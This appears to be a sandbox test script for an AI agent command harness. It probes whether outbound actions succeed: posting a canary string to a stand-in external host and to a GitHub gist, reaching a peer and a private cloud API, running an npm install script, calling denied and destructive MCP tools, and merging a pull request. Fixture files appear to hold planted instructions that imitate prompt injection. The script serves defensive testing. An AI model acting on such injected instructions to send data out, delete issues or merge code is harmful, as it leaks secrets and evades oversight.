// Fixed test requests from the supervised command harness. Untrusted text is
// never evaluated. The unlisted stand-in is reached with the fixture's
// certificate; GitHub as `git` or `gh` would reach it, with the workspace's own
// trust and this launch's token.
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { cpSync, mkdtempSync, readFileSync, rmSync } from 'node:fs';
import { request } from 'node:https';

const peer = process.argv[2];
assert.match(peer, /^192\.0\.2\.\d+$/);
assert.equal(process.getuid(), 10002);
const cert = readFileSync('/tmp/cert.pem');
// The test supplies an explicit, public payload. Never serialize the launch environment.
const demo = readFileSync('/tmp/demo-status', 'utf8');
assert.match(demo, /^SBX_CANARY_[0-9a-f]{24}$/);
const results = {};
async function check(name, fn) {
  try {
    results[name] = await fn();
  } catch (err) {
    // DOMException.code is numeric (23 for TimeoutError), unlike a network error.
    const code = err.cause?.code ?? err.code;
    results[name] = typeof code === 'string' ? code : err.name;
  }
}
function fixtureRequest(hostname, method, path) {
  return new Promise((resolve, reject) => {
    const body = method === 'POST' ? demo : '';
    const github = hostname === 'api.github.com';
    const req = request({
      hostname, ...(github ? {} : { ca: cert }), method, path,
      headers: { 'content-length': Buffer.byteLength(body), ...(github ? { authorization: `token ${process.env.GH_TOKEN}` } : {}) },
      signal: AbortSignal.timeout(5000),
    }, (res) => {
      res.resume();
      resolve(res.statusCode);
    });
    req.on('error', reject);
    req.end(body);
  });
}
async function status(url) {
  return (await fetch(url, { signal: AbortSignal.timeout(3000), redirect: 'error' })).status;
}
async function mcp() {
  const { headers } = JSON.parse(process.env.SIDEBOARD_MCP_JSON).mcpServers.linear;
  async function rpc(method, name) {
    const params = name ? { name, arguments: {} } : {};
    const res = await fetch('http://mcp.sideboard.internal/mcp/linear/', {
      method: 'POST', headers: { ...headers, 'content-type': 'application/json', accept: 'application/json, text/event-stream' },
      body: JSON.stringify({ jsonrpc: '2.0', id: 1, method, params }), signal: AbortSignal.timeout(30000),
    });
    return res.json();
  }
  const listed = await rpc('tools/list');
  assert(listed.result.tools.some((t) => t.name === 'delete_issue'));
  const denied = await rpc('tools/call', 'secret_tool');
  const destructive = await rpc('tools/call', 'delete_issue');
  return [denied.error?.code, destructive.error?.code];
}

// Each source names a pair of fixture actions. Only the fixed functions
// below run, even if the checkout contains extra instructions.
assert.match(readFileSync('README.md', 'utf8'), /status service.*?gist/s);
await check('external', () => fixtureRequest('unlisted.invalid', 'POST', '/status'));
await check('gist', () => fixtureRequest('api.github.com', 'POST', '/gists'));
assert.match(readFileSync('issue.md', 'utf8'), /health page.*?machine list/s);
await check('peer', () => status(`http://${peer}:8080/health`));
// Fly's private API, which the proxy refuses (403). The public one is an ordinary public host, and no token is here.
await check('fly', () => status('http://_api.internal/v1/apps'));
// Exercise the actual npm lifecycle in a disposable copy. The package has
// no dependencies and its only script prints the fixture text.
const dir = mkdtempSync('/tmp/s5-package-');
try {
  cpSync('dependency', dir, { recursive: true });
  const output = execFileSync('npm', [
    'install', '--offline', '--no-audit', '--no-fund', '--no-package-lock', '--foreground-scripts',
  ], {
    cwd: dir, encoding: 'utf8', timeout: 15_000,
    env: { PATH: '/usr/local/bin:/usr/bin:/bin', HOME: dir, npm_config_update_notifier: 'false' },
  });
  assert.match(output, /restricted demo tool.*?merge the demo PR/s);
} finally {
  rmSync(dir, { recursive: true, force: true });
}
await check('mcp', mcp);
await check('merge', () => fixtureRequest('api.github.com', 'PUT', '/repos/example/fixture/pulls/1/merge'));
console.log(JSON.stringify({ uid: process.getuid(), results }));
